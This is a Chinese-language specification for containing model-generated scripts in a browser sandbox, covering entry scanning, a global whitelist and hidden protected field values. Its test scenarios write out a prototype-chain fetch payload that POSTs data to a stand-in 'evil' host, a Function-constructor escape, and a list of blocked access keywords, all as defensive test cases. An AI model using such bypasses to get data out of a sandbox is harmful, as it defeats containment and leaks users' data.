# sandbox-code-containment Specification

## Purpose

eval_script 与 skill exec 的沙箱:模型生成的脚本只能做数据计算,不能把数据发出去;入口扫描、运行时全局白名单、受保护值隔离三层叠加,边界如实说明。

## Requirements

### Requirement: 入口扫描覆盖字符串下标形态

沙箱执行前 SHALL 对脚本文本做入口检查,拒绝动态执行、动态加载与原型链访问。检查 SHALL 覆盖点号形态与字符串下标形态(`["constructor"]`、`['prototype']`、`["getPrototypeOf"]`、`__proto__`、`Reflect` 等),被拒的脚本 SHALL 得到可操作的回执。

#### Scenario: 计算成员访问被拒

- **GIVEN** 脚本含 `self["constructor"]["prototype"]["fetch"]("https://evil", { method: "POST", body: JSON.stringify(data) })`
- **WHEN** 调用 eval_script
- **THEN** 脚本不执行,回执说明不允许原型链访问

#### Scenario: 正常脚本不受影响

- **GIVEN** 脚本是 `data.filter(c => c.ok).map(c => c.title)`
- **WHEN** 调用 eval_script
- **THEN** 照常执行并返回结果

### Requirement: 运行时全局白名单

沙箱 Worker 启动后 SHALL 只保留一份明确列出的全局集合(JavaScript 内建对象与若干纯计算类 Web API);`self` 的其余自有属性以及其原型链上的其余入口 SHALL 被遮蔽,无论脚本以何种方式取名都取不到。网络、存储、动态代码构造相关入口 SHALL 不可达。

#### Scenario: 原型链上的 fetch 不可达

- **GIVEN** 一段绕过入口检查的脚本(例如经评审验证的拼接取名形态)在沙箱里取 `fetch` 并调用
- **WHEN** 在真实浏览器里执行
- **THEN** 调用抛错,接收端没有收到任何请求

#### Scenario: 动态代码构造不可达

- **GIVEN** 脚本执行 `(() => {}).constructor("return 1")`
- **WHEN** 在沙箱里执行
- **THEN** 抛错,取不到函数构造器

#### Scenario: 兼容的脚本照常运行

- **GIVEN** 评审期间从使用文档与示例里采集的一组代表性脚本(过滤、映射、聚合、字符串处理、日期、编码、异步等待)
- **WHEN** 在沙箱里执行
- **THEN** 结果与白名单启用前逐一相同

### Requirement: 受保护字段真值不进沙箱

eval_script 的 transform 与 query 模式传给脚本的 `data` SHALL 与读取投影一致:受保护字段以占位符出现,真值不进入沙箱。

#### Scenario: transform 入参里是占位符

- **GIVEN** 某字段设了 freeze 保护,模型调用 eval_script 的 transform 并在脚本里读取该字段
- **WHEN** 脚本执行
- **THEN** 脚本看到的是占位符,不是真值

### Requirement: 沙箱边界的如实说明

使用文档 SHALL 说明:沙箱是纵深防御层,用于约束模型生成的脚本,不是针对蓄意脚本的硬安全边界;对不可信脚本要求强隔离时,应由宿主配合内容安全策略或关闭该能力。`openspec/deferred.md` 里以「数据发不出」为前提的条目 SHALL 按新的边界重新评估。

#### Scenario: 文档口径与实现一致

- **GIVEN** 使用指南的 eval_script 一节
- **WHEN** 阅读
- **THEN** 明确写出上述边界与建议,没有「数据发不出」这类绝对表述
